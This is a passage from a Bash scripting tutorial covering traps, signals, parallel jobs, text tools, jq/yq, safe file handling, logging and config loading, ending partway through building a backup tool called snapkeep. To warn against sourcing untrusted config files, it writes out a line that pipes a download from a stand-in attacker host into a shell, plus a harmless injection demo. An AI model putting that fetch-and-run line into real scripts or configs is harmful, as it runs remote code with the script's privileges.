cp "$work_dir/release/app" ~/.local/bin/
# No manual cleanup needed: the trap handles every exit path
```

Set the trap *right after* creating the thing it cleans up. That way there's no window where the resource exists without a cleanup plan.

#### `ERR`, `INT` and `TERM`
```bash
trap 'echo "error on line $LINENO: $BASH_COMMAND" >&2' ERR    # A command failed
trap 'echo "interrupted" >&2; exit 130' INT                   # Ctrl+C
trap 'echo "terminated" >&2; exit 143' TERM                   # kill, systemd stop
```

- **`ERR`** fires when a command fails (the same cases where `set -e` would exit). It's the best way to know *which* line killed your script. Add `set -E` so it also fires inside functions.
- **`INT`** is Ctrl+C; **`TERM`** is the polite "please stop" signal from `kill` or `systemctl stop`. By calling `exit` in these traps, you make sure the `EXIT` trap runs your cleanup too.
- The `EXIT` trap is your single source of cleanup; the others mostly log and then `exit`.

```mermaid
sequenceDiagram
  participant S as Script
  participant B as Bash
  participant C as cleanup()
  S->>B: trap cleanup EXIT
  S->>B: trap INT handler that exits 130
  Note over S: working, then the user presses Ctrl+C
  B->>S: run INT trap, log interrupted, exit 130
  B->>C: exiting, so run the EXIT trap
  C->>C: remove temp files and release lock
  C-->>B: done, script exits with 130
```

#### Single Quotes in Traps
Write trap commands in **single quotes**. With double quotes, variables are expanded when the trap is *set*, not when it *fires*: `trap "rm -f $tmp" EXIT` bakes in today's value of `$tmp` (and breaks if it has spaces). Better yet, put the logic in a function and trap the function name.

> **Try It Yourself (3 mins):**
> ```bash
> printf '%s\n' '#!/usr/bin/env bash' 'set -Eeuo pipefail' \
>   'd="$(mktemp -d)"; echo "made $d"' \
>   'trap '\''rm -rf -- "$d"; echo "cleaned $d"'\'' EXIT' \
>   'trap '\''echo "failed at line $LINENO" >&2'\'' ERR' \
>   'sleep "${1:-0}"' 'false' > /tmp/trap.sh
> bash /tmp/trap.sh       # watch ERR, then EXIT fire
> bash /tmp/trap.sh 30    # press Ctrl+C: cleanup still runs
> ```

---

### 21. Signals, Background Jobs, `wait` and `xargs -P`

Sometimes the fastest way to finish ten slow things is to do them at the same time.

#### Background Jobs: `&` and `wait`
A trailing `&` starts a command in the background and moves on immediately. `$!` holds its PID; `wait` pauses until background jobs finish:

```bash
mkdir -p logs
for host in web1 web2 web3; do
  ssh -n "$host" 'sudo apt-get update -qq' > "logs/$host.log" 2>&1 &
done
wait                                    # Wait for ALL of them
echo "all hosts updated"
```

Plain `wait` doesn't tell you which ones failed. To check each job's exit code, keep the PIDs:

```bash
declare -A pids
for host in web1 web2 web3; do
  ssh -n "$host" uptime > "logs/$host.log" 2>&1 &
  pids[$host]=$!
done
failed=0
for host in "${!pids[@]}"; do
  if ! wait "${pids[$host]}"; then echo "FAILED: $host" >&2; failed=1; fi
done
exit "$failed"
```

(Bash 4.3 added `wait -n`, which returns as soon as *any* job finishes; it's handy for "keep at most N running" loops.)

#### Signals in 60 Seconds
A **signal** is a tiny message the OS delivers to a process. The ones scripts care about:

| Signal | Number | Sent by | Default effect |
| :--- | :--- | :--- | :--- |
| `SIGINT` | 2 | Ctrl+C | Stop |
| `SIGTERM` | 15 | `kill PID`, `systemctl stop`, `docker stop` | Stop (politely; can be trapped) |
| `SIGKILL` | 9 | `kill -9 PID` | Stop immediately (can't be trapped; no cleanup!) |
| `SIGHUP` | 1 | Terminal closed | Stop (`nohup` ignores it) |
| `SIGPIPE` | 13 | Writing to a pipe nobody reads | Stop (exit 141) |

```bash
kill "$pid"                 # SIGTERM: "please finish up"
kill -0 "$pid" 2>/dev/null && echo "still running"   # Signal 0 = "do you exist?"
sleep 300 & wait $!         # Waiting with wait (not a bare sleep) lets traps fire promptly
```

That last line is subtle: Bash only runs a trap *between* commands. If your script is stuck in a long foreground `sleep`, a `TERM` won't be handled until `sleep` ends. Backgrounding it and calling `wait` lets the trap run immediately.

Reach for `kill -9` last, because it skips every cleanup trap. Send `TERM`, wait a few seconds, *then* escalate.

#### `xargs -P`: Easy Parallelism
`xargs` turns lines of input into command arguments; `-P N` runs up to N at once. It's the simplest way to parallelize a big batch:

```bash
# Compress every .log file, 4 at a time, safe with any filename (-r skips running gzip if 0 files match; Section 24)
find /var/log/myapp -name '*.log' -print0 | xargs -0 -r -n 1 -P 4 gzip

# Check HTTP status of many URLs, 8 at a time
xargs -n 1 -P 8 curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' < urls.txt
```

`-n 1` means one argument per command. Use `-P "$(nproc)"` on Linux to match your CPU count (`sysctl -n hw.ncpu` on macOS). For heavier jobs, GNU `parallel` is a dedicated tool with progress bars, retries and per-job logs.

> **Try It Yourself (3 mins):**
> ```bash
> time (sleep 2; sleep 2; sleep 2)                  # ~6 s
> time (sleep 2 & sleep 2 & sleep 2 & wait)         # ~2 s
> seq 1 8 | xargs -n 1 -P 4 sh -c 'sleep 1; echo "job $0 done"'
> ```

---

### 22. Text Processing in Scripts: `grep`, `sed`, `awk`, `cut`, `sort`, `uniq`, `tr`

Bash is bad at processing text by itself and great at handing text to tools that are good at it. These seven are on every Unix system. The Linux guide's Section 29 introduced `grep` and `awk` interactively; here's how to use them *inside scripts*, safely.

| Tool | Job | Script-friendly example |
| :--- | :--- | :--- |
| `grep` | Find lines matching a pattern | `grep -E '^(ERROR\|WARN)' app.log` |
| `sed` | Edit lines in a stream | `sed 's/localhost/db.internal/g' in.conf` |
| `awk` | Columns, math, mini-reports | `awk '$9 >= 500 { n++ } END { print n+0 }' access.log` |
| `cut` | Pull fields by delimiter | `cut -d, -f1,3 data.csv` |
| `sort` | Sort lines (`-n`, `-r`, `-k`, `-u`) | `sort -t, -k2,2n data.csv` |
| `uniq` | Collapse *adjacent* duplicates | `sort \| uniq -c \| sort -rn` |
| `tr` | Translate or delete characters | `tr '[:upper:]' '[:lower:]'` |

#### `grep` in Scripts
```bash
if grep -q "^$user:" /etc/passwd; then echo "exists"; fi   # -q: quiet, just the exit code
grep -F -- "$literal_text" file                  # -F: fixed string, no regex surprises
grep -c ERROR app.log || true                    # Count; exits 1 on zero matches (set -e!)
grep -rl --include='*.sh' 'set -e' .             # Which files contain it
```

Use `-F` whenever the pattern comes from a variable; otherwise a `.` or `*` in user input becomes regex. And remember `grep` exits **1 when nothing matches**, which counts as a failure under `set -e` and `pipefail`.

#### `sed` for Substitutions
```bash
sed -E 's/version = "[^"]+"/version = "2.0.0"/' Cargo.toml   # -E: extended regex
sed -n '10,20p' big.log                                     # Print lines 10-20 only
sed '/^#/d; /^$/d' config                                   # Drop comments and blank lines
sed "s|@HOST@|$host|g" template > out                       # Any delimiter works: | avoids / clashes
```

Only interpolate a shell variable into `sed` when you trust or have validated its value: characters like `&`, `\`, `|` or newlines corrupt the substitution (and on GNU `sed`, untrusted input can even execute commands via the `e` flag). For arbitrary strings, pass values via environment variables (`envsubst`) or `awk -v` instead. In-place editing also differs between GNU and macOS: `sed -i 's/a/b/' f` on Linux, `sed -i '' 's/a/b/' f` on macOS (Section 35). For portable scripts, write to a temp file and `mv` it back.

#### `awk`: When `cut` Isn't Enough
`awk` splits each line into fields `$1`, `$2`… and runs a small program on each. It's a full language; in scripts, a few patterns cover most needs:

```bash
awk '{ print $1 }' access.log | sort | uniq -c | sort -rn | head    # Top client IPs
awk -F, 'NR > 1 { sum += $3 } END { printf "total: %.2f\n", sum }' sales.csv   # Floats!
df -P | awk 'NR > 1 && $5+0 > 90 { print $6 " is " $5 " full" }'  # Disks over 90%
awk -v limit="$max" '$2 > limit' data.txt        # Pass Bash values with -v, never by pasting
```

That last line is important: build `awk` programs in single quotes and pass values with `-v`. Splicing `$max` into the program text is a small code-injection bug.

#### `cut`, `sort`, `uniq`, `tr` Together
```bash
cut -d: -f7 /etc/passwd | sort | uniq -c | sort -rn     # Which login shells are used
tr -d '\r' < windows.txt > unix.txt                     # Strip CRLF carriage returns
tr -s ' ' < messy.txt                                   # Squeeze repeated spaces
sort -u emails.txt > unique.txt                         # Sort and de-duplicate
```

> [!TIP]
> **Set `LC_ALL=C` for predictable sorting and speed.** `sort` and `grep` follow your locale, so the same script can sort differently on two machines. `LC_ALL=C sort` sorts by plain byte values, and it's often much faster on big files.

> **Try It Yourself (4 mins):** Make a fake access log and answer three questions with one pipeline each:
> ```bash
> printf '%s\n' "198.51.100.7 GET /a 200" "203.0.113.9 GET /b 500" \
>   "198.51.100.7 GET /c 404" "192.0.2.4 GET /a 200" "198.51.100.7 GET /a 500" > /tmp/access.log
> awk '{ print $1 }' /tmp/access.log | sort | uniq -c | sort -rn   # requests per IP
> awk '$4 >= 500' /tmp/access.log | wc -l                          # server errors
> awk '{ print $3 }' /tmp/access.log | sort | uniq -c              # hits per path
> ```

---

### 23. JSON and YAML: `jq` and `yq`

Modern infrastructure talks JSON (APIs, `kubectl -o json`, `aws`, `gh`) and YAML (Kubernetes, GitHub Actions, Docker Compose). Parsing either with `grep` and `sed` is a trap: it works until someone reformats the file. Use real parsers.

#### `jq`: The JSON Swiss Army Knife
`jq` takes JSON on stdin and a small filter program in single quotes:

```bash
curl -fsS https://api.github.com/repos/jqlang/jq | jq '.stargazers_count'
echo '{"name":"web","ports":[80,443]}' | jq -r '.name'          # web  (-r: raw, no quotes)
jq -r '.ports[]' <<< '{"ports":[80,443]}'                       # 80 and 443, one per line
jq -r '.items[] | select(.status == "failed") | .id' runs.json   # Filter objects
jq -r '.[] | [.name, .size] | @tsv' files.json                  # To tab-separated rows
jq '.replicas = 3' deploy.json > deploy.json.new                # Modify (write to a NEW file)
```

Three habits for scripts:

```bash
# 1. Pass shell values with --arg (string) or --argjson (number/bool/JSON), never by pasting
jq --arg u "$user" '.users[] | select(.name == $u)' users.json

# 2. Build JSON safely instead of with string concatenation
payload="$(jq -n --arg msg "$message" --argjson n "$count" '{text: $msg, count: $n}')"
curl -fsS -H 'Content-Type: application/json' -d "$payload" https://hooks.example.com/notify

# 3. Use -e to make "missing or null" an error your script can test
if ! version="$(jq -er '.version' package.json)"; then echo "no version field" >&2; exit 1; fi
```

Pasting a variable into a `jq` filter breaks the moment it contains a quote. `jq -n --arg` produces correctly escaped JSON every time, even if `$message` contains quotes or newlines.

#### `yq`: `jq` for YAML
The most common `yq` today is Mike Farah's Go version, which uses `jq`-like syntax on YAML (and JSON, XML and more):

```bash
yq '.spec.replicas' deploy.yaml                      # Read a value
yq -i '.spec.replicas = 3' deploy.yaml               # Edit in place, keeping the YAML layout
yq -o=json '.' config.yaml | jq '.database'          # Convert YAML to JSON and hand it to jq
tag="v2.3.1" yq -i '.image.tag = strenv(tag)' values.yaml   # Pass a value via the environment
```

> [!WARNING]
> **There are two different tools called `yq`.** Mike Farah's Go `yq` (from GitHub releases, Homebrew and Snap) and an older Python `yq` (a wrapper around `jq`, installed with `pip`) have different flags and syntax. Some Linux distro packages ship the Python one. Run `yq --version` before trusting a copied command.

> **Try It Yourself (3 mins):**
> ```bash
> echo '[{"name":"alpha","ok":true},{"name":"beta","ok":false}]' > /tmp/s.json
> jq -r '.[] | select(.ok | not) | .name' /tmp/s.json
> jq -n --arg who "O'Brien \"the brave\"" '{greeting: ("hi " + $who)}'
> jq 'length' /tmp/s.json
> ```

---

### 24. Files Safely: `find`, `-print0` and `xargs -0`

Filenames on Linux can contain spaces, quotes, asterisks, leading dashes and even newlines. Only two characters are forbidden: `/` and the NUL byte (`\0`). That's why the bulletproof way to pass lists of filenames between programs is to **separate them with NUL**.

#### The Problem
```bash
find . -name '*.txt' | xargs rm      # Breaks on "my notes.txt" (two args), quotes, newlines
for f in $(find . -name '*.txt'); do rm "$f"; done   # Same bug, different shape
```

#### The Fixes, From Simplest Up

```bash
# 1. Let find run the command itself; {} + batches many files per call
find . -name '*.txt' -exec rm -- {} +

# 2. NUL-separated into xargs (-0 reads NUL input; -r skips running if nothing matched on GNU Linux)
find . -name '*.log' -mtime +30 -print0 | xargs -0 -r rm -f --

# 3. NUL-separated into a Bash loop (read -d '' reads up to a NUL)
while IFS= read -r -d '' f; do
  printf 'processing [%s]\n' "$f"
done < <(find . -type f -name '*.jpg' -print0)

# 4. NUL-separated into an array (Bash 4.4+)
mapfile -d '' -t images < <(find . -type f -name '*.png' -print0)
```

#### `find` Options You'll Use in Scripts

| Option | Meaning |
| :--- | :--- |
| `-type f` / `-type d` | Files only / directories only |
| `-name '*.log'` / `-iname` | Name pattern (quote it!) / case-insensitive |
| `-mtime +7` / `-mmin -30` | Modified more than 7 days ago / less than 30 minutes ago |
| `-size +100M` | Bigger than 100 MB |
| `-maxdepth 1` | Don't descend into subfolders |
| `-path ./node_modules -prune -o … -print` | Skip a directory tree |
| `-delete` | Delete matches (put it LAST; test without it first) |
| `-print0` | Output NUL-separated names |

Always quote the pattern in `-name '*.log'`. Unquoted, the shell expands `*.log` in the *current* directory before `find` ever sees it.

#### Globs Are Safe Too
For files in one directory, a plain glob is already safe with any name, as long as you quote the variable:

```bash
shopt -s nullglob                  # No match? empty list instead of the literal pattern
for f in ./incoming/*.csv; do
  import_csv "$f"
done
shopt -s globstar                  # Bash 4+: ** matches across directories
for f in ./src/**/*.sh; do shellcheck "$f"; done
```

Starting globs with `./` protects against a file named `-rf` being read as an option.

> **Try It Yourself (3 mins):**
> ```bash
> mkdir -p /tmp/evil && cd /tmp/evil
> touch "plain.txt" "two words.txt" "./-n.txt" $'new\nline.txt'
> find . -name '*.txt' | xargs ls -l                  # watch it break
> find . -name '*.txt' -print0 | xargs -0 -r ls -l -- # works for all four (and safe when empty)
> ```

---

### 25. Dates, Logging Helpers, Colors and `tput`

A script that runs unattended needs to tell you what it did, when, and what went wrong. A few tiny helpers make every script you write from now on easier to operate.

#### Dates You'll Actually Need
```bash
date +%F                          # 2026-12-03          (file names; sorts correctly)
date +%Y%m%d-%H%M%S               # 20261203-021500     (unique per second)
date -u +%Y-%m-%dT%H:%M:%SZ       # 2026-12-03T07:15:00Z (ISO 8601, UTC: best for logs)
date +%s                          # Seconds since 1970 ("epoch"), for arithmetic
printf '%(%F %T)T\n' -1           # Bash 4.2+: format "now" without starting date at all
```

Doing date *math* is where Linux and macOS differ (Section 35): GNU `date -d '3 days ago' +%F` vs. BSD `date -v -3d +%F`. For simple "older than N days" checks, avoid date math entirely and use `find -mtime +N`.

#### A Logging Helper
```bash
log()  { printf '%s [%s] %s\n' "$(date +%Y-%m-%dT%H:%M:%S%z)" "$1" "${*:2}" >&2; }
info() { log INFO "$@"; }
warn() { log WARN "$@"; }
die()  { log ERROR "$@"; exit 1; }

info "starting backup of $src"
warn "disk is 91% full"
die "cannot reach $host"
```

Every line gets a timestamp and a level, and everything goes to **stderr** so stdout stays clean for data. Under systemd, stderr lands in the journal automatically; under cron, redirect it to a file. To write to the system log directly, `logger -t myscript "message"` sends a line to syslog or journald.

#### Colors, Done Politely
Colors help humans scan output, but escape codes are garbage in log files and CI. Only use them when the output is a terminal, and respect the `NO_COLOR` convention (no-color.org): if that environment variable is set, don't color.

```bash
red="" yellow="" green="" bold="" reset=""
if [[ -t 2 && -z ${NO_COLOR:-} ]] && command -v tput >/dev/null; then
  if (( $(tput colors 2>/dev/null || echo 0) >= 8 )); then
    red="$(tput setaf 1)" yellow="$(tput setaf 3)" green="$(tput setaf 2)"
    bold="$(tput bold)" reset="$(tput sgr0)"
  fi
fi

warn() { printf '%sWARN%s %s\n' "$yellow" "$reset" "$*" >&2; }
ok()   { printf '%s%sOK%s   %s\n' "$bold" "$green" "$reset" "$*" >&2; }
```

`tput` asks the terminal database for the right codes instead of hardcoding `\e[31m`. It also does more: `tput cols` (terminal width), `tput cup 0 0` (move the cursor), `tput el` (clear to end of line).

#### Timing
```bash
start=$SECONDS
do_the_slow_thing
info "finished in $(( SECONDS - start ))s"
```

> **Try It Yourself (2 mins):** Paste the color block and `warn`/`ok` into a script that calls both. Run it in a terminal, then run `./it.sh 2>&1 | cat` and `NO_COLOR=1 ./it.sh`. Colors should only appear in the first case.

---

### 26. Config Files and `.env` Loading

Hardcoded paths and hostnames make a script a one-off. Settings in a config file make it a tool. The question is *how* you read that file, because the easy way is also the dangerous way.

#### The Easy Way: `source`
A config file that's just Bash assignments can be loaded with `source`:

```bash
# /etc/myapp/backup.conf
DEST_DIR=/srv/backups
KEEP=14
```

```bash
config="${CONFIG:-/etc/myapp/backup.conf}"
if [[ -r $config ]]; then source "$config"; fi
: "${DEST_DIR:=/var/backups}" "${KEEP:=7}"     # Defaults for anything not set
```

This is fine **if and only if** the config file is as trusted as the script itself: same owner, not writable by anyone else. `source` *executes* the file. A line like `KEEP=7; curl https://evil.example | sh` in the config runs with your script's privileges, which might be root.

#### The `.env` Pattern
Many projects keep settings in a `.env` file (`KEY=value` lines) shared with Docker Compose and app frameworks. The common Bash way to load one into the environment:

```bash
set -a              # Auto-export every variable assigned from now on
source ./.env
set +a
```

Same warning: this executes the file. It also fails on `.env` syntax that isn't valid Bash (spaces around `=`, unquoted values with spaces), because `.env` isn't really one standard format.

#### The Safe Way: Parse, Don't Execute
For configs you don't fully control, read them as *data*: accept only `KEY=value` lines, only keys you expect, and never evaluate anything:

```bash
load_config() {
  local file="$1" key value
  while IFS='=' read -r key value || [[ -n $key ]]; do
    key="${key//[[:space:]]/}"                  # Trim spaces from the key
    [[ -z $key || $key == \#* ]] && continue     # Skip blanks and comments
    value="${value%\"}"; value="${value#\"}"     # Strip optional surrounding quotes
    case $key in
      DEST_DIR | KEEP | LOG_FILE) printf -v "$key" '%s' "$value" ;;   # Allow-list only
      *) echo "ignoring unknown key: $key" >&2 ;;
    esac
  done < "$file"
}
```

`printf -v "$key"` assigns to the variable *named* by `$key`, without `eval`. Combined with the allow-list in `case`, nothing in the file can ever run as code.

#### Precedence: Who Wins?
The convention users expect, from weakest to strongest:

1. Defaults hardcoded in the script.
2. A system config file (`/etc/tool.conf`).
3. A user config file (`~/.config/tool/config`).
4. Environment variables (`TOOL_KEEP=3 tool …`).
5. Command-line flags (`--keep 3`).

Part 4's tool implements a simpler version of this ladder: defaults, then a config file, then flags.

> [!CAUTION]
> **Don't commit `.env` files with real secrets.** Add `.env` to `.gitignore`, commit a `.env.example` with fake values (`API_KEY=changeme-not-a-real-key`), and load real secrets from a secrets manager or a file with `chmod 600` (Section 36).

> **Try It Yourself (3 mins):** Create a config file with `KEEP=3`, `# a comment`, a blank line, `DEST_DIR="/tmp/x"` and `EVIL=$(touch /tmp/pwned)`. Load it once with `load_config` above and once with `source`. Check whether `/tmp/pwned` exists after each, then `rm -f /tmp/pwned`.

---

## Part 4: Build a Real Tool, Step by Step

Time to put everything together. Over the next six sections we'll build **`snapkeep`**, a backup-and-rotate tool good enough to run on a real server every night: options and a config file, logging, a lock so two copies can't collide, a dry-run mode, careful error handling, tests, and a systemd timer. The Linux guide's Section 22 wrote a 10-line backup script; this is what that script grows into when it has to be trusted.

Each section shows the next piece of the file, in order. Paste the pieces into one file called `snapkeep` and you have the complete, working tool (about 250 lines). It was tested with Bash 3.2 and 5.x, on Linux (with `flock`) and macOS (without it).

### 27. The Plan: What "Production-Grade" Means

Before writing code, write down what the tool must do and what could go wrong. That list *is* the design.

**What it does:** `snapkeep [options] SOURCE_DIR` makes `DEST/NAME-YYYYmmdd-HHMMSS.tar.gz` and deletes all but the newest `KEEP` backups.

**What could go wrong, and the answer for each:**

| Risk | Defense | Section |
| :--- | :--- | :--- |
| Spaces or odd characters in paths | Quote everything; sanitize the backup name | 28, 29 |
| Typos in options or config | Strict validation, clear errors, exit code 1 | 29 |
| Two runs at once (slow disk, manual run during the timer) | A lock per destination with `flock` | 30 |
| Backing up into the folder being backed up | Refuse if the destination is inside the source | 30 |
| Crash or Ctrl+C mid-write leaves a half archive | Write to a temp file, verify, then rename; `EXIT` trap cleans up | 30, 31 |
| Rotation deletes the wrong files | Match only our exact naming pattern | 31 |
| "What would it do?" before trusting it | `--dry-run` | 29, 31 |
| Silent failure at 2 a.m. | Timestamped logs to stderr (journal) and optional file; `ERR` trap | 28, 30 |

```mermaid
flowchart TD
  A["snapkeep --dest D --keep N SRC"] --> B["parse_args: flags into opt_ variables"]
  B --> C["settle_settings: defaults, then config file, then flags; validate"]
  C --> D["set traps: EXIT cleanup, ERR, INT, TERM"]
  D --> E["prepare_dest: refuse dest inside source, mkdir, take lock"]
  E --> F["make_backup: tar to temp file, verify, rename"]
  F --> G["rotate: delete all but newest N"]
  G --> H["log done, exit 0"]
  E -- "already locked" --> X["log error, exit 1"]
  F -- "tar fails" --> Y["ERR trap logs line, EXIT trap removes temp file"]
```

### 28. Skeleton, Settings and Logging

The top of the file: shebang, a header comment that says what it does, strict mode, and every variable the script uses, declared up front. Declaring them all here makes `set -u` happy and gives a reader one place to see all the state.

```bash
#!/usr/bin/env bash
#
# snapkeep: make a timestamped .tar.gz backup of a directory and keep
# only the newest N copies. Safe to run from cron or a systemd timer.
#
# Usage: snapkeep [options] SOURCE_DIR      (see: snapkeep --help)

set -Eeuo pipefail
shopt -s nullglob

readonly PROG=${0##*/}
readonly VERSION="1.0.0"

# Defaults. A config file overrides these; command-line flags override both.
DEST_DIR="/var/backups/snapkeep"
KEEP=7
NAME=""
LOG_FILE=""

# Runtime state.
DRY_RUN=0
VERBOSE=0
SOURCE_DIR=""
TMP_FILE=""
LOCK_DIR=""
opt_dest="" opt_keep="" opt_name="" opt_log="" opt_config=""
```

A few choices to notice. `nullglob` is on because rotation uses a glob, and "no backups yet" must mean an empty list. `PROG=${0##*/}` (Section 9) gives the program's name without its path for messages. Settings in `UPPER_CASE` are the ones a config file may change; `opt_*` hold raw flag values until we know the config file's values too.

Next, logging and help. Every message goes to stderr with a timestamp and level, and optionally to a log file as well. Under systemd, stderr goes straight to the journal, so `LOG_FILE` is mainly for cron.

```bash
# ---------------------------------------------------------------- logging --

log() {
  local level=$1
  shift
  local line
  line="$(date '+%Y-%m-%dT%H:%M:%S%z') [$level] $PROG: $*"
  printf '%s\n' "$line" >&2
  if [[ -n $LOG_FILE ]]; then
    printf '%s\n' "$line" >>"$LOG_FILE"
  fi
}
info()  { log INFO "$@"; }
warn()  { log WARN "$@"; }
debug() { if ((VERBOSE)); then log DEBUG "$@"; fi; }
die()   { log ERROR "$@"; exit 1; }

usage() {
  cat <<USAGE
Usage: $PROG [options] SOURCE_DIR

Back up SOURCE_DIR to DEST/NAME-YYYYmmdd-HHMMSS.tar.gz and keep the newest N.

Options:
  -d, --dest DIR      where backups go        (default: $DEST_DIR)
  -k, --keep N        how many to keep        (default: $KEEP)
  -N, --name NAME     backup name prefix      (default: SOURCE_DIR's basename)
  -c, --config FILE   read KEY=VALUE settings (DEST_DIR, KEEP, NAME, LOG_FILE)
  -l, --log FILE      also append log lines to FILE
  -n, --dry-run       show what would happen, change nothing
  -v, --verbose       print debug messages
  -h, --help          show this help and exit
  -V, --version       show the version and exit
USAGE
}
```

`debug` only prints with `--verbose`. Note the `if` instead of `((VERBOSE)) && log …`: as the last command of a function, a false `&&` would make `debug` itself "fail" and trip `set -e` (Section 5). The here-doc in `usage` isn't quoted because we *want* `$PROG`, `$DEST_DIR` and `$KEEP` to expand, so `--help` shows the real defaults.

### 29. Options, Config and Validation

Three helpers come first. `run` is the heart of dry-run mode: every command that changes something goes through it, so dry-run is one `if` instead of fifty. `printf '%q'` prints the command with shell quoting, so a path with spaces is shown exactly. `load_config` is the safe parser from Section 26, reading `KEY=VALUE` lines as data with an allow-list.

```bash
# ---------------------------------------------------------------- helpers --

# Run a command, or just describe it in dry-run mode.
run() {
  local cmd
  printf -v cmd '%q ' "$@"
  if ((DRY_RUN)); then
    info "[dry-run] would run: ${cmd% }"
    return 0
  fi
  debug "running: ${cmd% }"
  "$@"
}

need_arg() {
  if [[ $# -lt 2 || $2 == -* ]]; then
    die "option $1 needs a value (try --help)"
  fi
}

# Read KEY=VALUE lines without executing anything (never `source` a config).
load_config() {
  local file=$1 key value
  [[ -r $file ]] || die "cannot read config file: $file"
  while IFS='=' read -r key value || [[ -n $key ]]; do
    key=${key//[[:space:]]/}
    [[ -z $key || $key == \#* ]] && continue
    value=${value%\"}
    value=${value#\"}
    case $key in
      DEST_DIR) DEST_DIR=$value ;;
      KEEP)     KEEP=$value ;;
      NAME)     NAME=$value ;;
      LOG_FILE) LOG_FILE=$value ;;
      *)        warn "ignoring unknown key in $file: $key" ;;
    esac
  done <"$file"
}
```

Then argument parsing with the long-options pattern from Section 18, and `settle_settings`, which applies the precedence ladder (defaults, then config, then flags) and validates everything before any work starts:

```bash
parse_args() {
  while (($# > 0)); do
    case $1 in
      -d | --dest)   need_arg "$@"; opt_dest=$2; shift 2 ;;
      --dest=*)      opt_dest=${1#*=}; shift ;;
      -k | --keep)   need_arg "$@"; opt_keep=$2; shift 2 ;;
      --keep=*)      opt_keep=${1#*=}; shift ;;
      -N | --name)   need_arg "$@"; opt_name=$2; shift 2 ;;
      --name=*)      opt_name=${1#*=}; shift ;;
      -c | --config) need_arg "$@"; opt_config=$2; shift 2 ;;
      --config=*)    opt_config=${1#*=}; shift ;;
      -l | --log)    need_arg "$@"; opt_log=$2; shift 2 ;;
      --log=*)       opt_log=${1#*=}; shift ;;
      -n | --dry-run) DRY_RUN=1; shift ;;
      -v | --verbose) VERBOSE=1; shift ;;
      -h | --help)   usage; exit 0 ;;
      -V | --version) printf '%s %s\n' "$PROG" "$VERSION"; exit 0 ;;
      --)            shift; break ;;
      -*)            die "unknown option: $1 (try --help)" ;;
      *)             break ;;
    esac
  done
  (($# == 1)) || die "expected exactly one SOURCE_DIR (try --help)"
  SOURCE_DIR=$1
}

settle_settings() {
  if [[ -n $opt_config ]]; then load_config "$opt_config"; fi
  if [[ -n $opt_dest ]]; then DEST_DIR=$opt_dest; fi
  if [[ -n $opt_keep ]]; then KEEP=$opt_keep; fi
  if [[ -n $opt_name ]]; then NAME=$opt_name; fi
  if [[ -n $opt_log ]]; then LOG_FILE=$opt_log; fi

  [[ -d $SOURCE_DIR ]] || die "source is not a directory: $SOURCE_DIR"
  [[ $KEEP =~ ^[1-9][0-9]*$ ]] || die "--keep must be a whole number >= 1, got: $KEEP"
  if [[ -z $NAME ]]; then
    NAME=$(basename -- "$SOURCE_DIR")
    NAME=${NAME//[^A-Za-z0-9._-]/-}   # "my site" -> "my-site"
  fi
  [[ $NAME =~ ^[A-Za-z0-9._-]+$ && $NAME =~ [A-Za-z0-9] ]] ||
    die "backup name may only use letters, digits, . _ - (got: '$NAME'); try --name"
}
```

Validation is where most scripts are lazy and where production tools earn trust. `KEEP` must match a regex for whole numbers of 1 or more, because `--keep 0` would delete every backup and `--keep ten` would be silently treated as 0 in arithmetic (Section 8). A default backup name comes from the source folder's name with odd characters turned into dashes (`my site` becomes `my-site`), and an explicit name must be safe to put in a filename and a glob.

### 30. Locking, Safety Checks and Cleanup

#### Why a Lock?
If last night's backup is still running when tonight's starts (a slow network disk, a huge folder), two copies will race to rotate the same files. A **lock** makes the second copy refuse to start.

On Linux, `flock` (from util-linux) is the standard tool. The pattern is: open a lock file on a spare file descriptor (`exec 9>>file`), then ask for an exclusive lock on that descriptor. `-n` means "don't wait; fail right away if someone else has it." The kernel releases the lock automatically when the process exits, even after a crash or `kill -9`, so there are no stale locks to clean up.

macOS doesn't ship `flock`, so the fallback uses `mkdir`, which is *atomic*: if two processes try to create the same directory at once, exactly one succeeds. Its downside is that a crash (or `kill -9`) can leave the directory behind, so the error message says how to remove a stale one.

```bash
# -------------------------------------------------------- lock and cleanup --

acquire_lock() {
  local lock="$DEST_DIR/.snapkeep.lock"
  if command -v flock >/dev/null 2>&1; then
    exec 9>>"$lock"                 # fd 9 stays open until the script exits
    flock -n 9 || die "another snapkeep is already using $DEST_DIR"
  else
    LOCK_DIR="$lock.d"              # no flock (macOS): mkdir is atomic too
    mkdir -- "$LOCK_DIR" 2>/dev/null ||
      { LOCK_DIR=""; die "another snapkeep is using $DEST_DIR (stale? remove $lock.d)"; }
  fi
  debug "lock acquired on $lock"
}

cleanup() {
  local rc=$?
  if [[ -n $TMP_FILE && -e $TMP_FILE ]]; then rm -f -- "$TMP_FILE"; fi
  if [[ -n $LOCK_DIR ]]; then rmdir -- "$LOCK_DIR" 2>/dev/null || true; fi
  exit "$rc"
}

on_error() {
  log ERROR "command failed (status $1) at line $2: $3"
}
```

`cleanup` runs on every exit through the `EXIT` trap. It saves `$?` first (anything else would overwrite it), removes a half-written temp file if there is one, releases the fallback lock, and exits with the original status. `on_error` receives the failing status, line and command from the `ERR` trap so the log says exactly what broke.

#### Refusing to Back Up Into Yourself
If someone runs `snapkeep --dest /srv/site/backups /srv/site`, every backup would include all the previous ones: exponential growth until the disk fills. `abs_dir` resolves both paths to their real absolute form (`pwd -P` resolves symlinks), even when the destination doesn't exist yet, so the comparison can't be fooled by `../` or a symlink:

```bash
# ------------------------------------------------------------- the work --

# Print the physical absolute path of a directory, even if its last
# parts don't exist yet (we haven't created the destination yet).
abs_dir() {
  local dir=$1 rest="" base
  while [[ $dir == */ && $dir != / ]]; do dir=${dir%/}; done
  while [[ -n $dir && ! -d $dir ]]; do
    rest="/${dir##*/}$rest"
    dir=$(dirname -- "$dir")
  done
  base=$(cd -- "${dir:-/}" && pwd -P)
  if [[ -z $rest ]]; then
    printf '%s\n' "$base"
  else
    printf '%s%s\n' "${base%/}" "$rest"
  fi
}

prepare_dest() {
  local src_abs dest_abs
  src_abs=$(abs_dir "$SOURCE_DIR")
  dest_abs=$(abs_dir "$DEST_DIR")
  if [[ $dest_abs == "$src_abs" || $dest_abs == "${src_abs%/}"/* ]]; then
    die "destination $DEST_DIR is inside the source; the backup would eat itself"
  fi
  if [[ ! -d $DEST_DIR ]]; then
    run mkdir -p -- "$DEST_DIR"
  fi
  if (( ! DRY_RUN )); then
    acquire_lock
  fi
}
```

